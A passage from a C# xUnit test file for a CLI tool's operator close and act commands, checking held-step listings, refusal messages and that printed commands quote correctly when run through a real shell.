        Assert.Equal(held.Review.Id, Assert.Single(listed.GetProperty("reviews").EnumerateArray()).GetProperty("id").GetString());
    }

    [Fact]
    public void AnActOnAListingThatChangedPrintsHowToReadItAgainAndActFromIt()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        string listing = Save(f);
        string op = f.Estate.OperatorId;
        f.Review(step.Result, supersedes: step.Review.Id);

        CliHarness.Outcome refused = Act(f, "--ready", "--select", "STEP-1", "--by", op, "--from", listing);

        Assert.Equal(1, refused.Code);
        string save = $"{Prefix(f)} operator act --ready --by {op} --json";
        string then = $"{Prefix(f)} operator act --ready --by {op} --from {OperatorCommandLines.Quote(listing)} --select close:STEP-1";
        Assert.Contains($"\nRun: {save} > {OperatorCommandLines.Quote(listing)}\nthen: {then}", refused.Err, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));
        // Both commands, in order, carry out the act on the listing read again.
        CliHarness.Outcome read = Execute(f, save);
        Assert.Equal(0, read.Code);
        File.WriteAllText(listing, read.Out);
        Assert.Equal(0, Execute(f, then).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    [Fact]
    public void CloseListsHeldStepsApartAcceptsTheActsItemIdAndEachRefusalPrintsTheCommandThatWorks()
    {
        using var f = new OperatorCloseFixture();
        var step = f.Add("STEP-1");
        var held = f.Add("HELD", reviewOutcome: "findings");
        string op = f.Estate.OperatorId;
        string run = $"{Prefix(f)} operator close --select STEP-1 --by {op}";

        CliHarness.Outcome listed = Close(f);
        Assert.Equal(0, listed.Code);
        Assert.Contains("Held: 1 item not offered until what holds it clears\nclose:HELD  [close] HELD result  held: review\n", listed.Out, StringComparison.Ordinal);
        Assert.Contains($"  Why: Every current review of this exact result must pass, and review {held.Review.Id} by {held.Review.By} has outcome findings.\n", listed.Out, StringComparison.Ordinal);
        Assert.Contains($"Close: {Prefix(f)} operator close --select STEP-1 --by {op}\n", listed.Out, StringComparison.Ordinal);
        Assert.Equal("HELD", Assert.Single(Close(f, "--json").Json.GetProperty("held").EnumerateArray()).GetProperty("key").GetString());

        CliHarness.Outcome refused = Close(f, "--select", "HELD", "--select", "close:step-1", "--by", op);
        Assert.Equal(1, refused.Code);
        Assert.Contains($"HELD is held, not offered (close:HELD). Every current review of this exact result must pass, and review {held.Review.Id}", refused.Err, StringComparison.Ordinal);
        Assert.Contains("Ready to close: STEP-1. Nothing was written.", refused.Err, StringComparison.Ordinal);
        Assert.Contains("No ready step is named by HELD, so only the listing is printed and nothing is closed.", refused.Err, StringComparison.Ordinal);
        Assert.Equal($"{Prefix(f)} operator close", FirstRun(refused.Err));
        CliHarness.Outcome anonymous = Close(f, "--select", "STEP-1");
        Assert.Equal(2, anonymous.Code);
        Assert.Contains("A selection requires --by <operator>", anonymous.Err, StringComparison.Ordinal);
        Assert.Equal(run, FirstRun(anonymous.Err));
        // Whichever rule fails first, the printed command names the real operator, never a placeholder.
        foreach (string[] arguments in new[] { new[] { "--all", "--select", "STEP-1", "--by", op }, ["--all", "--select", "STEP-1"] })
        {
            CliHarness.Outcome both = Close(f, arguments);
            Assert.Equal(2, both.Code);
            Assert.Equal($"{Prefix(f)} operator close --all --by {op}", FirstRun(both.Err));
            Assert.Contains("\n or: " + run, both.Err, StringComparison.Ordinal);
        }

        CliHarness.Outcome repeated = Close(f, "--select", "STEP-1", "--select", "step-1");
        Assert.Equal(2, repeated.Code);
        Assert.Contains("Select each work-order key once.", repeated.Err, StringComparison.Ordinal);
        Assert.Equal(run, FirstRun(repeated.Err));
        Assert.DoesNotContain("<operator-id>", repeated.Err + anonymous.Err + listed.Out, StringComparison.Ordinal);
        Assert.Empty(f.Estate.Load().OfType("acceptance"));

        Assert.Equal(0, Execute(f, run).Code);
        Assert.Equal(step.Result.Id, Assert.Single(f.Estate.Load().OfType("acceptance")).Subject!.Id);
    }

    private static string Prefix(OperatorCloseFixture f) => "vericairn --estate " + OperatorCommandLines.Quote(f.Estate.Root);

    // The command after the first "Run: ".
    private static string FirstRun(string error)
    {
        string line = Assert.Single(error.Replace("\r\n", "\n", StringComparison.Ordinal).Split('\n'), l => l.StartsWith("Run: ", StringComparison.Ordinal));
        return line["Run: ".Length..];
    }

    // Runs a printed command line as the operator's shell reads it: its words are what PowerShell (on Windows) or /bin/sh (elsewhere)
    // hands a program, never a tokenizer of the test's own; with estate, in the estate's folder, which it names.
    private static CliHarness.Outcome Execute(OperatorCloseFixture f, string command, bool estate = false)
    {
        Assert.StartsWith("vericairn ", command, StringComparison.Ordinal);
        string[] words = Assert.IsType<string[]>(ShellWords(command["vericairn ".Length..], OperatingSystem.IsWindows()));
        return CliHarness.RunWithApi(f.Api, null, estate ? ["--estate", f.Estate.Root, .. words] : words);
    }

    // The words a shell reads from a command line's arguments, as it hands them to a program: PowerShell, through a script block that
    // writes each argument it receives, or /bin/sh, through printf. Null where that shell is not installed.
    private static string[]? ShellWords(string arguments, bool powerShell)
    {
        ProcessStartInfo start;
        if (powerShell)
        {
            string? shell = OperatingSystem.IsWindows() ? "powershell.exe" : OnPath("pwsh");
            if (shell is null) return null;
            string script = "[Console]::OutputEncoding = [Text.UTF8Encoding]::new($false); & { foreach ($word in $args) { [Console]::Out.Write($word); [Console]::Out.Write([char]0) } } " + arguments;
            start = new ProcessStartInfo(shell) { ArgumentList = { "-NoProfile", "-NonInteractive", "-EncodedCommand", Convert.ToBase64String(Encoding.Unicode.GetBytes(script)) } };
        }
        else
        {
            if (!File.Exists("/bin/sh")) return null;
            start = new ProcessStartInfo("/bin/sh") { ArgumentList = { "-c", "printf '%s\\0' " + arguments } };
        }

        start.UseShellExecute = false;
        start.RedirectStandardOutput = true;
        start.RedirectStandardError = true;
        start.StandardOutputEncoding = Encoding.UTF8;
        using Process process = Process.Start(start)!;
        Task<string> error = process.StandardError.ReadToEndAsync(TestContext.Current.CancellationToken);
        string output = process.StandardOutput.ReadToEnd();
        process.WaitForExit();
        Assert.True(process.ExitCode == 0, error.GetAwaiter().GetResult());
        string[] words = output.Split('\0');
        return words[..^1];
    }

    // A program on the search path, or null.
    private static string? OnPath(string name) => (Environment.GetEnvironmentVariable("PATH") ?? string.Empty).Split(Path.PathSeparator)
        .Where(d => d.Length > 0).Select(d => Path.Combine(d, name)).FirstOrDefault(File.Exists);

    // A step whose completed result no one has reviewed yet.
    private static void Unreviewed(OperatorCloseFixture f, string key)
    {
        var step = f.Add(key);
        f.Result(step.Attempt, supersedes: step.Result.Id);
    }

    // A submitted milestone held by an agent's review with findings; its acceptance's id.
    private static string Milestone(OperatorCloseFixture f, string title = "Finish MS-9")
    {
        RecordEnvelope order = f.Estate.Add("work-order", f.Estate.OperatorId, JsonSerializer.Serialize(new
        {
            key = "MS-9", kind = "milestone", title, intent = "Produce the milestone.", scope = MilestoneScope,
            exitQuestion = "Is MS-9 complete?", inputs = Array.Empty<string>(), deliverables = MilestoneDeliverables,
        }));
        f.Estate.Add("work-status", f.Estate.OperatorId, """{"status":"submitted","note":"Ready for acceptance."}""", order.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact milestone.", findings = Array.Empty<string>() }), order.Reference);
        return "milestone-acceptance:" + order.Id;
    }

    // A release candidate held by an agent's review with findings.
    private static RecordEnvelope Candidate(OperatorCloseFixture f)
    {
        RecordEnvelope product = f.Estate.Add("product", f.Estate.OperatorId, """{"name":"Example","slug":"example","summary":"A product.","editions":[{"name":"Community","slug":"community","summary":"Free."}],"surfaces":[{"name":"CLI","slug":"cli","summary":"Command line."}]}""");
        RecordEnvelope candidate = f.Estate.Add("release", f.Estate.OperatorId, $$"""{"version":"1.0.0","status":"candidate","repository":"Example/example","commit":"{{new string('1', 40)}}","artifacts":[{"name":"example.zip","hash":"sha256:{{new string('1', 64)}}","bytes":10,"platform":"linux-x64"}],"recordFormat":{"reads":[1,2,3],"writes":3},"evidence":[],"qualified":[],"signing":"unsigned developer build","limitations":[]}""", product.Reference);
        f.Estate.Add("review", f.Estate.BuilderId, JsonSerializer.Serialize(new { independence = "independent-agent", outcome = "findings", summary = "Inspected the exact candidate.", findings = Array.Empty<string>() }), candidate.Reference);
        return candidate;
    }

    // The listing the operator read, saved as operator act --ready --json writes it.
    private static string Save(OperatorCloseFixture f)
    {
        string path = Path.Combine(f.Estate.Root, "listing-" + Records.Identity.Ulid.NewUlid().Value + ".json");
        CliHarness.Outcome listed = Act(f, "--ready", "--by", f.Estate.OperatorId, "--json");
        Assert.Equal(0, listed.Code);
        File.WriteAllText(path, listed.Out);
        return path;
    }

    private static CliHarness.Outcome Act(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "act", .. arguments]);

    private static CliHarness.Outcome Close(OperatorCloseFixture fixture, params string[] arguments) =>
        CliHarness.RunWithApi(fixture.Api, null, ["--estate", fixture.Estate.Root, "operator", "close", .. arguments]);
}
